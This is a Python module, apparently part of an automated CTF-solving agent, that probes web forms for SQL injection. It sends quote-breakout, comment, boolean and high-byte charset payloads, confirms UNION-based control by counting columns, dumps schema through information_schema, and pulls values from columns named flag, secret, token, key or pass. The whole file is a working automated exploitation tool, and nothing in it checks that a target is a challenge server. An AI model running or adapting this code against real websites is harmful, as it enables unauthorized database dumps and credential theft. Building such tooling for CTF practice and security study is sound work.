from __future__ import annotations

from dataclasses import dataclass, field
from html import unescape
from html.parser import HTMLParser
import re
import time
from urllib.parse import quote, urlencode, urljoin, urlparse

import requests


AUTOPROBE_MARKER = "[autoprobe:web:v2]"

FLAG_RE = re.compile(r"(?i)\b(?:flag|ctf|nssctf|litctf|cyber)\{[^}\s<]{4,}\}")
SQL_ERROR_RE = re.compile(
    r"(?i)(sql syntax|mariadb|mysql|database error|sqlite|postgres|ora-\d+|"
    r"syntax.*near|unterminated|unclosed quotation)"
)
SQL_DEBUG_RE = re.compile(r"<pre[^>]*>(.*?)</pre>", re.IGNORECASE | re.DOTALL)
ROW_RE = re.compile(r"<tr[^>]*>(.*?)</tr>", re.IGNORECASE | re.DOTALL)
CELL_RE = re.compile(r"<td[^>]*>(.*?)</td>", re.IGNORECASE | re.DOTALL)
TAG_RE = re.compile(r"<[^>]+>")
IDENT_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]{0,63}$")


@dataclass(slots=True)
class WebProbeResult:
    hints: list[str] = field(default_factory=list)
    fact_description: str | None = None
    complete_description: str | None = None

    @property
    def solved(self) -> bool:
        return self.fact_description is not None and self.complete_description is not None


@dataclass(slots=True)
class FormInfo:
    action: str
    method: str
    inputs: list[str]


@dataclass(slots=True)
class HttpSample:
    url: str
    status_code: int
    text: str
    headers: dict[str, str]

    @property
    def length(self) -> int:
        return len(self.text)

    @property
    def rows(self) -> list[list[str]]:
        rows: list[list[str]] = []
        for row_match in ROW_RE.finditer(self.text):
            cells = [
                _clean_html(cell_match.group(1))
                for cell_match in CELL_RE.finditer(row_match.group(1))
            ]
            if cells:
                rows.append(cells)
        return rows

    @property
    def sql_blocks(self) -> list[str]:
        return [_clean_html(match.group(1)) for match in SQL_DEBUG_RE.finditer(self.text)]

    @property
    def sql_error(self) -> bool:
        return bool(SQL_ERROR_RE.search(_clean_html(self.text)))

    @property
    def flag(self) -> str | None:
        match = FLAG_RE.search(_clean_html(self.text))
        return match.group(0) if match else None


@dataclass(frozen=True, slots=True)
class ProbeCase:
    name: str
    raw_value: str
    family: str
    purpose: str


@dataclass(frozen=True, slots=True)
class ProbeSignal:
    kind: str
    family: str
    case_name: str
    payload: str
    confidence: str
    evidence: str
    url: str


@dataclass(frozen=True, slots=True)
class UnionControl:
    strategy_id: str
    prefix: str
    column_count: int
    sample_rows: list[list[str]]


class _FormParser(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.forms: list[FormInfo] = []
        self._current: FormInfo | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        attrs_map = {name.lower(): value or "" for name, value in attrs}
        if tag.lower() == "form":
            self._current = FormInfo(
                action=attrs_map.get("action") or "",
                method=(attrs_map.get("method") or "get").lower(),
                inputs=[],
            )
            return
        if tag.lower() == "input" and self._current is not None:
            name = attrs_map.get("name")
            if name and name not in self._current.inputs:
                self._current.inputs.append(name)

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "form" and self._current is not None:
            self.forms.append(self._current)
            self._current = None


PROBE_CASES: tuple[ProbeCase, ...] = (
    ProbeCase("quote", "2%27", "quote_boundary", "single quote boundary"),
    ProbeCase("double_quote", "2%22", "quote_boundary", "double quote boundary"),
    ProbeCase("backslash_quote", "2%5c%27", "escape_boundary", "backslash parity"),
    ProbeCase("double_decoded_quote", "2%2527", "decoder_boundary", "extra decode"),
    ProbeCase("line_comment", "2%27--+", "comment_boundary", "line comment"),
    ProbeCase("hash_comment", "2%27%23", "comment_boundary", "hash comment"),
    ProbeCase("boolean_true", "2%20OR%201=1", "expression_boundary", "boolean true"),
    ProbeCase("boolean_false", "2%20AND%201=2", "expression_boundary", "boolean false"),
    ProbeCase("order_by", "2%20ORDER%20BY%206", "expression_boundary", "ORDER BY"),
    ProbeCase("high_byte_df_quote", "2%df%27", "charset_boundary", "high-byte quote"),
    ProbeCase("high_byte_bf_quote", "2%bf%27", "charset_boundary", "high-byte quote"),
    ProbeCase("high_byte_c0_quote", "2%c0%27", "charset_boundary", "high-byte quote"),
)


STRATEGY_PREFIXES: dict[str, tuple[str, ...]] = {
    "sql.plain_union": ("-1%20", "0%20"),
    "sql.quote_breakout_union": ("-1%27%20", "-1%22%20"),
    "sql.escape_parity_union": ("-1%5c%27%20", "-1%5c%5c%27%20"),
    "sql.charset_boundary_union": ("-1%df%27%20", "-1%bf%27%20", "-1%c0%27%20"),
}

SIGNAL_TO_STRATEGIES: dict[str, tuple[str, ...]] = {
    "charset_boundary": ("sql.charset_boundary_union",),
    "quote_boundary": ("sql.quote_breakout_union", "sql.plain_union"),
    "escape_boundary": ("sql.escape_parity_union", "sql.quote_breakout_union"),
    "decoder_boundary": ("sql.quote_breakout_union", "sql.escape_parity_union"),
    "comment_boundary": ("sql.quote_breakout_union",),
    "expression_boundary": ("sql.plain_union", "sql.quote_breakout_union"),
}


def run_web_auto_probe(origin: str, *, timeout_seconds: int = 25) -> WebProbeResult:
    if "://" not in origin and (":" in origin or "." in origin):
        origin = f"http://{origin}"
    parsed = urlparse(origin)
    if parsed.scheme not in {"http", "https"} or not parsed.netloc:
        return WebProbeResult()

    deadline = time.monotonic() + timeout_seconds
    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": "CyberCTF-Agent-autoprobe/2.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        }
    )
    result = WebProbeResult()

    try:
        root = _get(session, origin, deadline)
    except requests.RequestException as exc:
        result.hints.append(f"{AUTOPROBE_MARKER} Web preflight failed for origin: {exc}")
        return result

    forms = _extract_forms(root.text)
    result.hints.append(_surface_summary(root, origin, forms))

    endpoints = _candidate_endpoints(origin, forms)
    for endpoint, parameter in endpoints[:4]:
        if time.monotonic() >= deadline:
            break
        _probe_endpoint(session, endpoint, parameter, deadline, result)
        if result.solved:
            break
    return result


def _probe_endpoint(
    session: requests.Session,
    endpoint: str,
    parameter: str,
    deadline: float,
    result: WebProbeResult,
) -> None:
    try:
        baseline = [
            _get(session, _query_url(endpoint, {parameter: "1"}), deadline),
            _get(session, _query_url(endpoint, {parameter: "2"}), deadline),
        ]
        debug_baseline = _get_raw(session, endpoint, f"{parameter}=2&debug=1", deadline)
    except requests.RequestException:
        return

    rows = [row for sample in baseline for row in sample.rows]
    if rows:
        compact_rows = "; ".join(",".join(row[:5]) for row in rows[:3])
        result.hints.append(
            f"{AUTOPROBE_MARKER} endpoint={endpoint} parameter={parameter} "
            f"baseline_rows={compact_rows}"
        )

    debug_sql = _first_interesting_sql(debug_baseline)
    if debug_sql:
        result.hints.append(
            f"{AUTOPROBE_MARKER} endpoint={endpoint} parameter={parameter} "
            f"debug_sink={_shorten(debug_sql, 240)}"
        )

    signals: list[ProbeSignal] = []
    for case in PROBE_CASES:
        if time.monotonic() >= deadline:
            break
        try:
            sample = _get_raw(
                session,
                endpoint,
                f"{parameter}={case.raw_value}&debug=1",
                deadline,
            )
        except requests.RequestException:
            continue
        flag = sample.flag
        if flag:
            result.fact_description = (
                f"Auto-probe found a flag directly while probing {endpoint} "
                f"parameter {parameter}. Payload {case.raw_value} returned {flag}."
            )
            result.complete_description = "The challenge flag was directly present in a scoped response."
            return
        signals.extend(_extract_signals(case, sample, baseline, debug_baseline))

    for hint in _summarize_signals(endpoint, parameter, signals):
        result.hints.append(hint)

    union = _run_strategy_registry(session, endpoint, parameter, signals, deadline, result)
    if union is None:
        return
    _try_union_schema_dump(session, endpoint, parameter, union, deadline, result)


def _extract_signals(
    case: ProbeCase,
    sample: HttpSample,
    baseline: list[HttpSample],
    debug_baseline: HttpSample,
) -> list[ProbeSignal]:
    signals: list[ProbeSignal] = []
    baseline_lengths = [item.length for item in baseline]
    baseline_row_counts = [len(item.rows) for item in baseline]
    sql = _first_interesting_sql(sample)

    if sample.sql_error:
        signals.append(
            ProbeSignal(
                kind="server_error",
                family=case.family,
                case_name=case.name,
                payload=case.raw_value,
                confidence="high",
                evidence=_shorten(sql or _clean_html(sample.text), 240),
                url=sample.url,
            )
        )

    if sql and sql not in debug_baseline.sql_blocks:
        signals.append(
            ProbeSignal(
                kind="debug_sink",
                family=case.family,
                case_name=case.name,
                payload=case.raw_value,
                confidence="medium",
                evidence=_shorten(sql, 240),
                url=sample.url,
            )
        )

    if baseline_row_counts and len(sample.rows) not in baseline_row_counts:
        signals.append(
            ProbeSignal(
                kind="row_delta",
                family=case.family,
                case_name=case.name,
                payload=case.raw_value,
                confidence="medium",
                evidence=f"rows={len(sample.rows)} baseline_rows={baseline_row_counts}",
                url=sample.url,
            )
        )

    if baseline_lengths and all(abs(sample.length - size) > 80 for size in baseline_lengths):
        signals.append(
            ProbeSignal(
                kind="length_delta",
                family=case.family,
                case_name=case.name,
                payload=case.raw_value,
                confidence="low",
                evidence=f"length={sample.length} baseline_lengths={baseline_lengths}",
                url=sample.url,
            )
        )

    return signals


def _run_strategy_registry(
    session: requests.Session,
    endpoint: str,
    parameter: str,
    signals: list[ProbeSignal],
    deadline: float,
    result: WebProbeResult,
) -> UnionControl | None:
    strategy_ids = _rank_strategies(signals)
    if not strategy_ids:
        return None
    result.hints.append(
        f"{AUTOPROBE_MARKER} strategy_queue={', '.join(strategy_ids)} "
        "reason=signals promoted by response anomalies"
    )
    for strategy_id in strategy_ids:
        union = _verify_union_control(
            session,
            endpoint,
            parameter,
            strategy_id,
            STRATEGY_PREFIXES[strategy_id],
            deadline,
        )
        if union is None:
            continue
        result.hints.append(
            f"{AUTOPROBE_MARKER} strategy={strategy_id} confirmed union_control "
            f"column_count={union.column_count} sample_row={union.sample_rows[0] if union.sample_rows else []}"
        )
        return union
    return None


def _rank_strategies(signals: list[ProbeSignal]) -> list[str]:
    scores: dict[str, int] = {}
    for signal in signals:
        weight = {"high": 5, "medium": 3, "low": 1}.get(signal.confidence, 1)
        if signal.kind == "server_error":
            weight += 3
        for strategy in SIGNAL_TO_STRATEGIES.get(signal.family, ()):
            scores[strategy] = scores.get(strategy, 0) + weight
    return [
        item[0]
        for item in sorted(
            scores.items(),
            key=lambda item: (-item[1], item[0]),
        )
    ][:5]


def _verify_union_control(
    session: requests.Session,
    endpoint: str,
    parameter: str,
    strategy_id: str,
    prefixes: tuple[str, ...],
    deadline: float,
) -> UnionControl | None:
    for prefix in prefixes:
        for count in range(1, 9):
            columns = ",".join(str(index) for index in range(1, count + 1))
            sample = _union_sample(session, endpoint, parameter, prefix, columns, deadline)
            if sample is None or sample.sql_error:
                continue
            expected = [str(index) for index in range(1, count + 1)]
            for row in sample.rows:
                if row[:count] == expected:
                    return UnionControl(strategy_id, prefix, count, sample.rows)
    return None


def _try_union_schema_dump(
    session: requests.Session,
    endpoint: str,
    parameter: str,
    union: UnionControl,
    deadline: float,
    result: WebProbeResult,
) -> None:
    value_index = 1 if union.column_count >= 2 else 0

    def select_expr(expr: str, tail: str = "") -> HttpSample | None:
        columns = [str(index) for index in range(1, union.column_count + 1)]
        columns[value_index] = expr
        return _union_sample(
            session,
            endpoint,
            parameter,
            union.prefix,
            ",".join(columns) + tail,
            deadline,
        )

    db_sample = select_expr("database()")
    database_name = _first_value(db_sample, value_index) if db_sample else None
    if database_name:
        result.hints.append(f"{AUTOPROBE_MARKER} sql_context database={database_name!r}")

    table_sample = select_expr(
        "group_concat(table_name)",
        " FROM information_schema.tables WHERE table_schema=database()",
    )
    table_names = _split_csv_value(_first_value(table_sample, value_index) if table_sample else None)
    if table_names:
        result.hints.append(
            f"{AUTOPROBE_MARKER} sql_context tables={', '.join(table_names[:20])}"
        )

    column_sample = select_expr(
        "group_concat(table_name,0x3a,column_name)",
        " FROM information_schema.columns WHERE table_schema=database()",
    )
    column_pairs = _split_csv_value(_first_value(column_sample, value_index) if column_sample else None)
    if column_pairs:
        result.hints.append(
            f"{AUTOPROBE_MARKER} sql_context columns={', '.join(column_pairs[:40])}"
        )

    for table, column in _sensitive_targets(table_names, column_pairs):
        sample = select_expr(f"group_concat(`{column}`)", f" FROM `{table}`")
        if sample is None:
            continue
        flag = sample.flag
        if not flag:
            value = _first_value(sample, value_index)
            flag_match = FLAG_RE.search(value or "")
            flag = flag_match.group(0) if flag_match else None
        if not flag:
            continue
        payload = _union_url(
            endpoint,
            parameter,
            union.prefix,
            _columns_with_expr(union.column_count, value_index, f"`{column}`")
            + f" FROM `{table}` LIMIT 1",
        )
        result.fact_description = (
            f"Auto-probe solved the web challenge through the generic SQL union strategy "
            f"{union.strategy_id}. Payload {payload} returns {flag} from `{table}`.`{column}`. "
            f"Evidence: column_count={union.column_count}, database={database_name or 'unknown'}, "
            f"tables={','.join(table_names) if table_names else 'unknown'}."
        )
        result.complete_description = (
            "The flag was directly extracted from the challenge database through a "
            "reproducible SQL union control path."
        )
        return


def _summarize_signals(endpoint: str, parameter: str, signals: list[ProbeSignal]) -> list[str]:
    high_value = [
        signal
        for signal in signals
        if signal.kind in {"server_error", "row_delta"} or signal.confidence == "high"
    ][:6]
    if not high_value:
        return []
    hints = [
        f"{AUTOPROBE_MARKER} endpoint={endpoint} parameter={parameter} "
        f"signals={len(signals)} high_value={len(high_value)}"
    ]
    for signal in high_value:
        hints.append(
            f"{AUTOPROBE_MARKER} signal kind={signal.kind} family={signal.family} "
            f"case={signal.case_name} payload={signal.payload} evidence={signal.evidence}"
        )
    return hints


def _candidate_endpoints(origin: str, forms: list[FormInfo]) -> list[tuple[str, str]]:
    candidates: list[tuple[str, str]] = []
    for form in forms:
        if form.method != "get":
            continue
        endpoint = urljoin(origin, form.action or "")
        for name in form.inputs:
            if name and name not in {"debug", "submit", "csrf", "token"}:
                candidates.append((endpoint, name))
    if not candidates:
        candidates.append((origin, "id"))
    seen: set[tuple[str, str]] = set()
    unique: list[tuple[str, str]] = []
    for item in candidates:
        if item in seen:
            continue
        seen.add(item)
        unique.append(item)
    return unique


def _union_sample(
    session: requests.Session,
    endpoint: str,
    parameter: str,
    prefix: str,
    select_sql: str,
    deadline: float,
) -> HttpSample | None:
    try:
        return _get(session, _union_url(endpoint, parameter, prefix, select_sql), deadline)
    except requests.RequestException:
        return None


def _union_url(endpoint: str, parameter: str, prefix: str, select_sql: str) -> str:
    encoded_sql = quote(select_sql, safe=",()_.*=<>")
    return _get_raw_url(
        endpoint,
        f"{parameter}={prefix}UNION%20SELECT%20{encoded_sql}%23&debug=1",
    )


def _columns_with_expr(column_count: int, value_index: int, expr: str) -> str:
    columns = [str(index) for index in range(1, column_count + 1)]
    columns[value_index] = expr
    return ",".join(columns)


def _sensitive_targets(table_names: list[str], column_pairs: list[str]) -> list[tuple[str, str]]:
    targets: list[tuple[str, str]] = []
    table_set = {name for name in table_names if IDENT_RE.match(name)}
    for pair in column_pairs:
        if ":" not in pair:
            continue
        table, column = pair.split(":", 1)
        if not IDENT_RE.match(table) or not IDENT_RE.match(column):
            continue
        text = f"{table}.{column}".lower()
        if any(token in text for token in ("flag", "secret", "token", "key", "pass")):
            targets.append((table, column))
    for table in sorted(table_set):
        if "flag" in table.lower() and (table, "flag") not in targets:
            targets.append((table, "flag"))
    return targets[:8]


def _first_value(sample: HttpSample | None, index: int) -> str | None:
    if sample is None:
        return None
    for row in sample.rows:
        if len(row) > index and row[index]:
            return row[index]
    return None


def _split_csv_value(value: str | None) -> list[str]:
    if not value:
        return []
    return [item.strip() for item in value.split(",") if item.strip()]


def _first_interesting_sql(sample: HttpSample) -> str | None:
    for block in sample.sql_blocks:
        if "SELECT" in block.upper() or "WHERE" in block.upper():
            return block
    return sample.sql_blocks[0] if sample.sql_blocks else None


def _surface_summary(root: HttpSample, origin: str, forms: list[FormInfo]) -> str:
    parsed = urlparse(origin)
    title = _extract_title(root.text)
    server = root.headers.get("server", "")
    summary = f"{AUTOPROBE_MARKER} Web preflight: HTTP {root.status_code}"
    if title:
        summary += f", title={title!r}"
    if server:
        summary += f", server={server!r}"
    if forms:
        form_bits = [
            f"{form.method.upper()} {form.action or parsed.path or '/'} inputs={','.join(form.inputs) or '-'}"
            for form in forms[:3]
        ]
        summary += f", forms={'; '.join(form_bits)}"
    return summary


def _extract_forms(text: str) -> list[FormInfo]:
    parser = _FormParser()
    parser.feed(text)
    return parser.forms


def _extract_title(text: str) -> str | None:
    match = re.search(r"<title[^>]*>(.*?)</title>", text, re.IGNORECASE | re.DOTALL)
    if not match:
        return None
    return _clean_html(match.group(1)) or None


def _query_url(endpoint: str, params: dict[str, str]) -> str:
    separator = "&" if "?" in endpoint else "?"
    return f"{endpoint}{separator}{urlencode(params)}"


def _get_raw_url(endpoint: str, query: str) -> str:
    separator = "&" if "?" in endpoint else "?"
    return f"{endpoint}{separator}{query}"


def _get_raw(session: requests.Session, endpoint: str, query: str, deadline: float) -> HttpSample:
    return _get(session, _get_raw_url(endpoint, query), deadline)


def _get(session: requests.Session, url: str, deadline: float) -> HttpSample:
    last_error: requests.RequestException | None = None
    for attempt in range(2):
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            break
        timeout = max(0.5, min(8.0, remaining))
        try:
            response = session.get(url, timeout=timeout, allow_redirects=False)
        except requests.RequestException as exc:
            last_error = exc
            if attempt == 0 and deadline - time.monotonic() > 0.75:
                time.sleep(0.2)
                continue
            raise
        response.encoding = response.encoding or "utf-8"
        return HttpSample(
            url=response.url,
            status_code=response.status_code,
            text=response.text,
            headers={key.lower(): value for key, value in response.headers.items()},
        )
    if last_error is not None:
        raise last_error
    raise requests.Timeout(f"deadline exceeded before requesting {url}")


def _clean_html(value: str) -> str:
    text = TAG_RE.sub("", value)
    return unescape(text).strip()


def _shorten(value: str, limit: int) -> str:
    text = " ".join(value.split())
    if len(text) <= limit:
        return text
    return text[: limit - 3] + "..."
